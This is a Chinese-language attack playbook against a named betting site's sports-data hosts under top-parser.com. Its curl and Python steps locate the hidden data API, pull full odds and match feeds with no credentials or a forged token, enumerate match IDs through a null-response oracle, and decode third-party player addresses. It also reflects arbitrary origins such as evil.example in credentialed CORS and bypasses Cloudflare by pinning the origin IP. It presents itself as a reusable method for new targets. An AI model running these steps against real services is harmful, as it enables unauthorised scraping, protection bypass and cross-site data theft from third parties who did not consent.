# top-parser 赛事数据面：/lp-feed 与 /match/{id} 零鉴权 + CORS 反射任意 Origin 且允许凭据

## 0. 前置与适用面

- 目标形态：体育博彩/赛事聚合站的前端（SPA）通过 **SDUI / 远程模板**把后端数据服务域名下发给浏览器，数据服务独立托管在另一个域名上（本族为 `*.top-parser.com`，与站点主域不同源）。
- 零账号 / 零 Cookie / 零 Authorization / 零 Token，任何公网客户端均可复现。
- 主机指纹：`server: cloudflare`；根路径 `/` 返回 **404 + 19B 正文 `page not found`**（Go 默认 404 文案），说明是 Go 系服务；未命中路径一律 404/19B。
- DNS：本族 `match-storage-partners.top-parser.com`、`api-gateway.top-parser.com`、`video-translations.top-parser.com` 均解析到同一 `194.67.193.0/24` 段（本轮为 `194.67.193.129`），裸 IP `--resolve` 直连同样 200，Cloudflare 可绕过。
- **通道铁律**：一律 `curl -sS --noproxy '*'` 直连。走本机/平台 mitm 代理会改写响应或出现 TLS/000 假阴性。

## 1. 如何找到这个域名（换目标时的通用定位法）

不要只打品牌主站，数据面通常在前端模板/打包产物里：

```bash
# ① SDUI / 远程模板接口（本族为 /api/web/v2/sdui/templates/by-types）——匿名可读
curl -sS --noproxy '*' -m 30 \
  'https://1win.com/api/web/v2/sdui/templates/by-types?country=US' -o sdui.json
grep -oE '"[a-zA-Z]*[Aa]piUrl":"[^"]+"' sdui.json
# 命中 "matchStoragePartnersApiUrl":"https://match-storage-partners.top-parser.com"
# 同时会有 "apiUrl":"https://api-gateway.top-parser.com"

# ② 前端 chunk 里逆真实调用（本族 top-events-*.js）
#   fetch(`${apiUrl}/lp-feed?lang=..&matchesLimit=..&localeId=..&tournamentId=..`, {headers:{Authorization:`Bearer landing`}})
#   fetch(`${apiUrl}/match/${matchId}?lang=..`, {headers:{Authorization:`Bearer landing`}})
```

要点：`Bearer landing` 只是**前端硬编码的假值**，不是凭据（见第 3 步）。

## 2. 主判据一：零凭据即可读取 LP feed

```bash
H='https://match-storage-partners.top-parser.com'
curl -sS --noproxy '*' -m 30 -o lp_small.json \
  -w 'code=%{http_code} size=%{size_download} type=%{content_type}\n' \
  "$H/lp-feed?lang=en&matchesLimit=5&localeId=7"
# 实测：code=200；content-type: application/json; charset=utf-8
```

去掉 `matchesLimit` 即一次性拉全量（无速率限制、无归属校验）：

```bash
curl -sS --noproxy '*' -m 60 -o lp_full.json \
  -w 'code=%{http_code} size=%{size_download}\n' \
  "$H/lp-feed?lang=en&localeId=7"
# 实测：code=200；size≈360,873（另有轮次 362,839）——体积随时间/赛事数浮动

python3 - <<'PY'
import json
d=json.load(open('lp_full.json'))
feed=d['feed']
print('boards=%d matches=%d' % (len(feed), sum(len(b.get('matches',[])) for b in feed)))
print(sorted(feed[0]['matches'][0].keys()))
PY
# 实测：boards=9 matches=99（另一轮 96）；字段含 oddGroups(赔率)、homeTeamLogoUrl、broadcastUrl、categoryId、dateOfMatch
```

字段价值：全量赛事 + 对阵 + **赔率（oddGroups）** + 队标/背景图 URL + **直播 iframe 地址（broadcastUrl）**。竞品/聚合站可直接离线做价格镜像。

## 3. 主判据二：鉴权形同虚设（必须并发成对取样，别串行比）

⚠️ **关键坑**：这是**实时数据**，串行两次请求的 md5/体积天然会漂移（本轮串行对比就出现过 24465 vs 26514 的假差异）。必须**并发成对**发同一 URL，才能做「带不带 Authorization 是否影响响应」的判定：

```bash
for i in 1 2 3; do
  curl -sS --noproxy '*' -m 30 -o /tmp/n$i.json "$H/lp-feed?lang=en&matchesLimit=5&localeId=7" &
  curl -sS --noproxy '*' -m 30 -H 'Authorization: Bearer landing' \
       -o /tmp/y$i.json "$H/lp-feed?lang=en&matchesLimit=5&localeId=7" &
  wait
  echo "round$i:"; md5sum /tmp/n$i.json /tmp/y$i.json
done
# 实测 3/3 轮：
# 2b18cff89907fc2d8d47d7f937622eb7  n1.json
# 2b18cff89907fc2d8d47d7f937622eb7  y1.json      ← 逐字节一致（各 26514B）
# 换成伪造值同样放行：
curl -sS --noproxy '*' -m 30 -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Authorization: Bearer xyz123' "$H/lp-feed?lang=en&matchesLimit=5&localeId=7"
# 200
```

判据：**无头 / 前端原值 / 伪造值三组响应字节级一致** ⇒ 服务端根本没做鉴权（若鉴权真生效，无头应 401/403，伪造值也应 401/403）。

## 4. 主判据三：/match/{id} 单场详情零鉴权 + matchId 存在性 oracle

```bash
curl -sS --noproxy '*' -m 30 -o m.json -w 'code=%{http_code} size=%{size_download}\n' \
  "$H/match/41716848?lang=en"          # 实测 200 / 6,787~7,017B / application/json
curl -sS --noproxy '*' -m 30 "$H/match/1?lang=en"; echo
# 实测 200 / 14B / {"match":null}
```

判据：真实 id 返回完整对局对象（含 oddGroups/periodsScore/broadcastUrl）；不存在 id 返回 `{"match":null}` 且体积固定 14B。**两态字节可分 ⇒ 构成 matchId 存在性 oracle**，可批量枚举赛事 id（顺带拿到 `broadcastUrl` 里 base64 `ref` 解码出的第三方播放器地址与 sk）。

## 5. 主判据四：CORS 反射任意 Origin + allow-credentials: true

实请求：

```bash
curl -sS -D - -o /dev/null --noproxy '*' -m 30 \
  -H 'Origin: https://evil.example' "$H/lp-feed?lang=en&matchesLimit=1&localeId=7" \
  | grep -iE 'HTTP/|access-control|vary'
# 实测：
# HTTP/2 200
# access-control-allow-credentials: true
# access-control-allow-origin: https://evil.example
# vary: Origin, accept-encoding
```

换第二个 Origin 复核（排除只放行单值白名单）：

```bash
curl -sS -D - -o /dev/null --noproxy '*' -m 30 \
  -H 'Origin: https://attacker.test' "$H/lp-feed?lang=en&matchesLimit=1&localeId=7" \
  | grep -i 'access-control-allow-\(origin\|credentials\)'
# 实测：origin: https://attacker.test + credentials: true  ← 任意值反射
```

预检：

```bash
curl -sS -D - -o /dev/null --noproxy '*' -m 30 -X OPTIONS \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: authorization' \
  "$H/lp-feed" | grep -iE 'HTTP/|access-control'
# 实测 200 + allow-origin: https://evil.example + allow-credentials: true
# allow-headers: Origin,Content-Type,Authorization,Content-Disposition,Type,X-Partner-Id,X-Lang,Token,X-External-Partner-Id,traceparent,X-User-Location
# allow-methods: GET,OPTIONS,PUT,POST ; max-age: 259200
```

判据：`ACAO` 回显请求 Origin（非 `*`）+ `ACAC: true` ⇒ 任意站点可在受害者浏览器上下文内跨站读取该数据面（注意：若 ACAO 是 `*`，则 ACAC 无效，两者必须同时成立才算「带凭据跨站读」）。

## 6. 同族网关复测（一并纳入测绘）

```bash
curl -sS --noproxy '*' -m 60 -X POST -H 'Content-Type: application/json' -d '{}' \
  -o gw.json -w 'code=%{http_code} size=%{size_download}\n' \
  'https://api-gateway.top-parser.com/matches/get-many'
# 实测 200 / ≈4,599,648（另有轮次 4,583,779）—— 全量赛事/赔率 JSON

curl -sS --noproxy '*' -m 60 -X POST -H 'Content-Type: application/json' -d '{}' \
  -w 'code=%{http_code} size=%{size_download}\n' \
  'https://api-gateway.top-parser.com/sports/get-many'
# 实测 200 / 4,892
```
`x-external-partner-id` 不校验，空 body `{}` 即返回全量。

## 7. 源站直连（绕过 Cloudflare，判「是否只是 CDN 层放行」）

```bash
curl -sS -k --noproxy '*' -m 30 --resolve match-storage-partners.top-parser.com:443:194.67.193.129 \
  -w 'code=%{http_code} size=%{size_download}\n' \
  'https://match-storage-partners.top-parser.com/lp-feed?lang=en&matchesLimit=1&localeId=7'
# 实测 200 ⇒ 鉴权缺失在后端本身，不是边缘配置
```

## 8. 阳性未成立项（避免后续重复投入）

| 目标 | 结果 | 结论 |
|---|---|---|
| `GET https://video-translations.top-parser.com/sm/iframe?ref=..&t=..&lang=en` | 401 / 1523B / `Sorry, its disabled` | 签名/时效校验生效，**不是**可利用面 |
| `match-storage-partners` 路径枚举 `/matches /live /prematch /sports /tournaments /categories /users /health /metrics /swagger /openapi.json /docs /admin /debug` | 全 404 / 19B | 无其它接口暴露，别反复扫 |

## 9. 影响与边界（如实分级，别夸大）

- ✅ 确认：零凭据可持续拉取全量赛事/对阵/赔率/直播 iframe 地址（单次 36 万字节级、9 板块 96~99 场；单场详情 7KB）→ 竞品/聚合站可做完整价格镜像与篡改验证。
- ✅ 确认：CORS 反射任意 Origin + allow-credentials + 预检放行 `Authorization/Token/X-External-Partner-Id`，任意网页可在受害者浏览器上下文跨站读取该数据面。
- ✅ 确认：同族 `api-gateway` 的 `/matches/get-many`、`/sports/get-many` 空 body 即返回全量。
- ❌ 未成立：不涉及目标服务器权限、无写面、无持久化入口、无用户 PII → 故**不做**驻留/隧道，严重度按 medium 计。

## 10. 失败 / 误判常见原因

1. **串行对比 md5**：实时数据每轮都在变，串行必然出现「大小不同」的假阴性/假阳性。必须并发成对取样，或改用「无头 vs 有头」同轮 md5 + 体积双一致判据。
2. **走 mitm/平台代理**：响应被改写或 TLS EOF/000。必须 `--noproxy '*'`；必要时 `--resolve <host>:443:<源站IP>` 钉源站。
3. **只看根路径**：`/` 是 404/19B（Go 默认），不代表服务不存在；要看 `/lp-feed`、`/match/{id}` 具体路径。
4. **缺 `localeId`/`lang`**：部分实例会 400 或空 feed；用 `lang=en&localeId=7` 起手，再按返回里的 board 结构调参。
5. **把 `Bearer landing` 当凭据**：它是前端 chunk 里的公开常量，不能用于描述「凭据泄露」。
6. **误判 CORS**：只有 `ACAO` 回显具体 Origin + `ACAC: true` 同时成立才是「带凭据跨站读」；`ACAO: *` 时浏览器不允许带凭据。